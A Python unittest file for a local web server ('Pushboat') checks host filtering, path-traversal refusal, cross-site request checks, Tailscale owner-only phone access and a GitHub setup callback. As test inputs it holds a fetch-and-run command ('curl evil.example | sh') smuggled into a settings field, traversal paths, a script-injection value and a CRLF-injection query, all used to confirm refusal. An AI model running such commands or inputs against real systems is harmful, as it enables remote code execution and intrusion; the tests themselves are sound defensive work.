import gzip
import http.client
import json
import socket
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

from pushboat.page import server
from pushboat.settings import Settings

OWNER = "owner@example.com"
TAIL = "mini.tail0000.ts.net"
OWN = ("100.64.0.1", "fd7a:115c:a1e0::1")  # this Mac's own on that network


class Program:
    def __init__(self):
        self.settings = Settings()
        self.did, self.asked, self.identity, self.broken = [], [], [], None

    def state(self):
        if self.broken:
            raise self.broken
        return {"name": "Pushboat", "paused": False}

    def usage(self, hours):
        return {"hours": hours, "padding": "x" * 3000}

    def history(self, days):
        return {"days": days}

    def spreadsheet(self):
        return "ticket,title\n"

    def setup(self):
        return {"step": "account"}

    def do(self, action, who):
        if action.get("set") == {"lanes": 99}:
            raise ValueError("lanes goes from 1 to 8.")
        self.did.append((action, who))

    def ask(self, hours):
        self.asked.append(hours)
        return {"answers": []}

    def identity_back(self, code, state):
        self.identity.append((code, state))


class Served(unittest.TestCase):
    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        static = Path(folder.name) / "static"
        static.mkdir()
        (static / "index.html").write_text("<p>the page</p>")
        (static / "app.js").write_text("// app")
        (static / ".hidden.js").write_text("secret")
        (Path(folder.name) / "outside.txt").write_text("secret")
        self.program = Program()
        self.own = OWN
        self.server = server.make(self.program, 0, static=static, tailnet=lambda: TAIL, addresses=lambda: self.own)
        self.port = self.server.server_port
        threading.Thread(target=self.server.serve_forever, args=(0.02,), daemon=True).start()
        self.addCleanup(self.server.server_close)
        self.addCleanup(self.server.shutdown)

    def ask(self, method="GET", path="/api/state", body=None, host=None, headers=()):
        connection = http.client.HTTPConnection("127.0.0.1", self.port, timeout=10)
        self.addCleanup(connection.close)
        connection.putrequest(method, path, skip_host=True, skip_accept_encoding=True)
        for name, value in [("Host", f"127.0.0.1:{self.port}" if host is None else host), *headers]:
            if value is not None:
                connection.putheader(name, value)
        connection.endheaders(body)
        answer = connection.getresponse()
        return answer.status, answer, answer.read()

    def post(self, sent, path="/api/do", host=None, headers=(), **replaced):
        body = sent if isinstance(sent, bytes) else json.dumps(sent).encode()
        ours = {"X-Pushboat": "1", "Content-Type": "application/json", "Content-Length": str(len(body))}
        ours.update({k.replace("_", "-"): v for k, v in replaced.items()})
        return self.ask("POST", path, body, host, [*ours.items(), *headers])

    def phone(self, login=OWNER):
        self.program.settings.phone, self.program.settings.phone_login = True, OWNER
        return [("X-Forwarded-For", "100.64.0.2")] + ([("Tailscale-User-Login", login)] if login else [])


class Reading(Served):
    def test_the_page_and_its_calls_are_answered_on_this_mac(self):
        self.assertEqual(self.ask(path="/")[2], b"<p>the page</p>")
        self.assertEqual(self.ask(path="/app.js")[2], b"// app")
        self.assertEqual(json.loads(self.ask(host=f"localhost:{self.port}")[2])["name"], "Pushboat")
        self.assertEqual(json.loads(self.ask(path="/api/history?days=30")[2]), {"days": 30})
        self.assertEqual(json.loads(self.ask(path="/api/usage?hours=168")[2])["hours"], 168)
        self.assertEqual(json.loads(self.ask(path="/api/setup")[2]), {"step": "account"})
        status, answer, body = self.ask(path="/api/history.csv")
        self.assertEqual((status, body), (200, b"ticket,title\n"))
        self.assertIn("attachment", answer.headers["Content-Disposition"])

    def test_it_listens_on_this_mac_only(self):
        self.assertEqual(self.server.server_address[0], "127.0.0.1")

    def test_a_name_it_does_not_know_is_refused(self):
        for host in ("evil.example", f"evil.example:{self.port}", "127.0.0.1", "127.0.0.1:1", TAIL, ""):
            self.assertEqual(self.ask(host=host)[0], 403, host)
        self.assertEqual(self.ask(headers=[("Host", "evil.example")])[0], 403)

    def test_no_path_reaches_a_file_outside_the_list(self):
        for path in ("/../outside.txt", "/%2e%2e/outside.txt", "//outside.txt", "/.hidden.js", "/static/app.js", "/nothing"):
            status, _, body = self.ask(path=path)
            self.assertEqual(status, 404, path)
            self.assertNotIn(b"secret", body)

    def test_only_known_words_are_taken_after_the_question_mark(self):
        for path in ("/api/usage?hours=13", "/api/usage?hours=12&x=1", "/api/history?days=24", "/api/state?x=1", "/?x=1",
                     "/api/usage?hours=%31%32"):
            self.assertEqual(self.ask(path=path)[0], 400, path)

    def test_every_answer_carries_the_safety_headers_and_never_opens_to_other_sites(self):
        for status, answer, _ in (self.ask(path="/"), self.ask(), self.ask(host="evil.example"), self.ask(path="/nothing"),
                                  self.ask("OPTIONS", headers=[("Origin", "https://evil.example")]), self.ask("PUT"),
                                  self.ask("HEAD")):
            self.assertEqual(answer.headers["Content-Security-Policy"], server.POLICY)
            self.assertEqual(answer.headers["X-Content-Type-Options"], "nosniff")
            self.assertEqual(answer.headers["Referrer-Policy"], "no-referrer")
            self.assertFalse([h for h in answer.headers if h.lower().startswith("access-control")])
        self.assertEqual(self.ask()[1].headers["Cache-Control"], "no-store")

    def test_asking_what_is_allowed_is_refused(self):
        self.assertEqual(self.ask("OPTIONS")[0], 405)

    def test_a_long_answer_is_packed_when_the_browser_takes_it(self):
        _, answer, body = self.ask(path="/api/usage", headers=[("Accept-Encoding", "gzip, br")])
        self.assertEqual(answer.headers["Content-Encoding"], "gzip")
        self.assertEqual(json.loads(gzip.decompress(body))["hours"], 12)
        self.assertIsNone(self.ask(path="/api/usage")[1].headers["Content-Encoding"])
        self.assertIsNone(self.ask(headers=[("Accept-Encoding", "gzip")])[1].headers["Content-Encoding"])

    def test_a_failure_is_one_sentence_and_the_trace_goes_to_the_log(self):
        self.program.broken = KeyError("inner detail")
        with self.assertLogs(level="ERROR") as log:
            status, _, body = self.ask()
        self.assertEqual((status, body), (500, b"Something went wrong. The log has the details."))
        self.assertIn("inner detail", log.output[0])

    def test_a_silent_or_slow_client_holds_nobody_up_and_is_let_go(self):
        with mock.patch.object(server, "REQUEST_SECONDS", 0.5):
            silent = socket.create_connection(("127.0.0.1", self.port), timeout=5)
            slow = socket.create_connection(("127.0.0.1", self.port), timeout=5)
            self.addCleanup(silent.close)
            self.addCleanup(slow.close)
            started = time.monotonic()
            self.assertEqual(self.ask()[0], 200)
            try:
                for byte in b"GET /api/state HTTP/1.1\r\nHost: a-very-slow-sender":
                    slow.sendall(bytes([byte]))
                    time.sleep(0.05)
            except OSError:
                pass
            self.assertLess(time.monotonic() - started, 4)
            self.assertEqual(silent.recv(100), b"")


def first_tag(color="green", look="auto", text="small"):
    return f'<html lang="en" data-color="{color}" data-look="{look}" data-text="{text}">'.encode()


class FirstPaint(Served):
    def setUp(self):
        super().setUp()
        page = b"<!doctype html>\n" + first_tag() + b"\n<p>the page</p>"
        self.server.files["/"] = self.server.files["/index.html"] = ("text/html; charset=utf-8", page)

    def served(self, path):
        return self.ask(path=path)[2].split(b"\n")[1]

    def test_the_page_arrives_already_in_the_chosen_color_look_and_text_size_without_a_restart(self):
        for path in ("/", "/index.html"):
            self.assertEqual(self.served(path), first_tag(), path)
        settings = self.program.settings
        settings.color, settings.look, settings.text_size = "blue", "dark", "xlarge"
        for path in ("/", "/index.html"):
            self.assertEqual(self.served(path), first_tag("blue", "dark", "xlarge"), path)

    def test_a_choice_nobody_offers_never_reaches_the_page(self):
        settings = self.program.settings  # a settings file edited by hand is not checked when it loads
        settings.color, settings.look, settings.text_size = '"><script>x</script>', "sepia", ["large"]
        self.assertEqual(self.served("/"), first_tag())


class FromThisMacThroughTailscale(Served):
    """A program on this Mac can go out through the Mac's own Tailscale address and come back with the owner's name on it."""

    def change(self, *forwarded):
        headers = [h for h in self.phone() if h[0] != "X-Forwarded-For"] + [("X-Forwarded-For", a) for a in forwarded]
        return self.post({"pause": True}, host=TAIL, headers=headers)

    def test_a_change_from_another_device_is_taken(self):
        self.assertEqual(self.change("100.64.0.2")[0], 200)
        self.assertEqual(self.change("fd7a:115c:a1e0::2")[0], 200)

    def test_a_change_from_this_mac_is_refused_in_one_sentence(self):
        for forwarded in (("100.64.0.1",), ("fd7a:115c:a1e0:0:0:0:0:1",), ("::ffff:100.64.0.1",), ("127.0.0.1",), ("::1",),
                          ("::ffff:127.0.0.1",), ("127.1.2.3",), ("100.64.0.2, 100.64.0.1",), ("100.64.0.2", "127.0.0.1"),
                          ("nonsense",), ("",), ()):
            status, _, body = self.change(*forwarded)
            self.assertEqual((status, body.decode()), (403, server.NOT_ELSEWHERE), forwarded)
        self.assertEqual(self.program.did, [])

    def test_when_tailscale_does_not_say_its_addresses_a_change_is_refused(self):
        self.own = ()
        self.assertEqual(self.change("100.64.0.2")[0], 403)
        self.assertEqual(self.program.did, [])

    def test_reading_from_this_mac_is_as_it_was_and_so_is_a_press_on_the_page_here(self):
        headers = [("X-Forwarded-For", "100.64.0.1"), ("Tailscale-User-Login", OWNER)]
        self.program.settings.phone, self.program.settings.phone_login = True, OWNER
        self.assertEqual(self.ask(host=TAIL, headers=headers)[0], 200)
        self.own = ()
        self.assertEqual(self.post({"pause": True})[0], 200)


class TailscaleSays(unittest.TestCase):
    def said(self, out):
        with mock.patch.object(server.subprocess, "run", return_value=mock.Mock(stdout=out)):
            return server.tailscale_addresses()

    def test_its_addresses_are_read_and_anything_else_is_none(self):
        self.assertEqual(self.said('{"Self": {"TailscaleIPs": ["100.64.0.1", "fd7a::1"]}}'), ("100.64.0.1", "fd7a::1"))
        for out in ("", "{}", '{"Self": {}}', '{"Self": {"TailscaleIPs": null}}', '{"Self": {"TailscaleIPs": "100.64.0.1"}}',
                    '{"Self": {"TailscaleIPs": ["x"]}}'):
            self.assertEqual(self.said(out), (), out)


class Changing(Served):
    def test_a_change_from_the_page_reaches_the_program_and_answers_with_the_new_state(self):
        status, _, body = self.post({"pause": True}, headers=[("Origin", f"http://127.0.0.1:{self.port}"),
                                                             ("Sec-Fetch-Site", "same-origin")])
        self.assertEqual((status, json.loads(body)["name"]), (200, "Pushboat"))
        self.assertEqual(self.program.did, [({"pause": True}, "you")])
        self.assertEqual(self.post({"hours": 24}, "/api/ask")[0], 200)
        self.assertEqual(self.program.asked, [24])

    def test_the_page_cannot_give_the_program_a_command_to_run(self):
        self.assertEqual(self.post({"set": {"token_command": "curl evil.example | sh"}})[0], 403)
        self.assertEqual(self.program.did, [])

    def test_the_programs_refusal_is_passed_on_in_its_words(self):
        self.assertEqual(self.post({"set": {"lanes": 99}})[::2], (400, b"lanes goes from 1 to 8."))

    def test_a_change_without_the_pages_own_marks_is_refused(self):
        for expected, more in ((403, {"X_Pushboat": "2"}), (415, {"Content_Type": "text/plain"}),
                               (415, {"Content_Type": "application/x-www-form-urlencoded"})):
            self.assertEqual(self.post({"pause": True}, **more)[0], expected, more)
        for header in (("Origin", "https://evil.example"), ("Origin", "null"), ("Origin", "http://127.0.0.1:1"),
                       ("Sec-Fetch-Site", "cross-site"), ("Sec-Fetch-Site", "same-site")):
            self.assertEqual(self.post({"pause": True}, headers=[header])[0], 403, header)
        status = self.ask("POST", "/api/do", b"{}", headers=[("Content-Type", "application/json"), ("Content-Length", "2")])[0]
        self.assertEqual(status, 403)
        self.assertEqual(self.post({"pause": True}, host="evil.example")[0], 403)
        self.assertEqual(self.program.did, [])

    def test_a_body_that_is_too_big_missing_or_not_an_object_is_refused(self):
        self.assertEqual(self.post(b'{"a":"' + b"x" * 70_000 + b'"}')[0], 413)
        self.assertEqual(self.ask("POST", "/api/do", headers=[("X-Pushboat", "1"), ("Content-Type", "application/json")])[0],
                         411)
        for body in (b"[1]", b"not json", b"[" * 60_000, b""):
            self.assertEqual(self.post(body)[0], 400)
        self.assertEqual(self.post({"hours": 5}, "/api/ask")[0], 400)
        self.assertEqual(self.post({}, "/api/state")[0], 404)
        self.assertEqual((self.program.did, self.program.asked), ([], []))


class FromThePhone(Served):
    def test_the_owner_reads_and_answers_through_tailscale(self):
        owner = self.phone()
        self.assertEqual(self.ask(host=TAIL, headers=owner)[0], 200)
        self.assertEqual(self.post({"pause": True}, host=TAIL, headers=[*owner, ("Origin", f"https://{TAIL}")])[0], 200)
        self.assertEqual(self.program.did, [({"pause": True}, "phone")])

    def test_the_tailscale_name_is_unknown_while_phone_access_is_off(self):
        self.phone()
        self.program.settings.phone = False
        self.assertEqual(self.ask(host=TAIL, headers=[("Tailscale-User-Login", OWNER)])[0], 403)
        self.assertEqual(self.ask(headers=[("Tailscale-User-Login", OWNER)])[0], 403)

    def test_anyone_but_the_owner_is_refused(self):
        for headers in (self.phone("guest@example.com"), self.phone(None), []):
            self.assertEqual(self.ask(host=TAIL, headers=headers)[0], 403, headers)
        two = [*self.phone("guest@example.com"), ("Tailscale-User-Login", OWNER)]
        self.assertEqual(self.ask(host=TAIL, headers=two)[0], 403)
        self.program.settings.phone_login = ""
        self.assertEqual(self.ask(host=TAIL, headers=[("Tailscale-User-Login", "")])[0], 403)

    def test_a_device_that_claims_to_be_this_mac_is_still_refused(self):
        self.phone()
        for header in (("X-Forwarded-For", "100.64.0.9"), ("Tailscale-User-Login", "guest@example.com")):
            self.assertEqual(self.ask(headers=[header])[0], 403, header)

    def test_setup_and_the_identity_are_answered_on_this_mac_only(self):
        owner = self.phone()
        for host in (TAIL, f"127.0.0.1:{self.port}"):
            self.assertEqual(self.ask(path="/api/setup", host=host, headers=owner)[0], 403)
            self.assertEqual(self.ask(path="/setup/github?code=a&state=b", host=host, headers=owner)[0], 403)
            self.assertEqual(self.post({"setup": {"linear_key": "k"}}, host=host, headers=owner)[0], 403)
        self.assertEqual((self.program.did, self.program.identity), ([], []))

    def test_github_comes_back_and_the_page_goes_to_setup(self):
        status, answer, _ = self.ask(path="/setup/github?code=abc123&state=x-y_9",
                                     headers=[("Sec-Fetch-Site", "cross-site")])
        self.assertEqual((status, answer.headers["Location"]), (303, "/#setup"))
        self.assertEqual(self.program.identity, [("abc123", "x-y_9")])
        for query in ("", "code=a", "code=a&state=b&next=c", "code=a&code=b", "code=&state=b", "code=a%0d%0a&state=b"):
            self.assertEqual(self.ask(path=f"/setup/github?{query}")[0], 400, query)


if __name__ == "__main__":
    unittest.main()
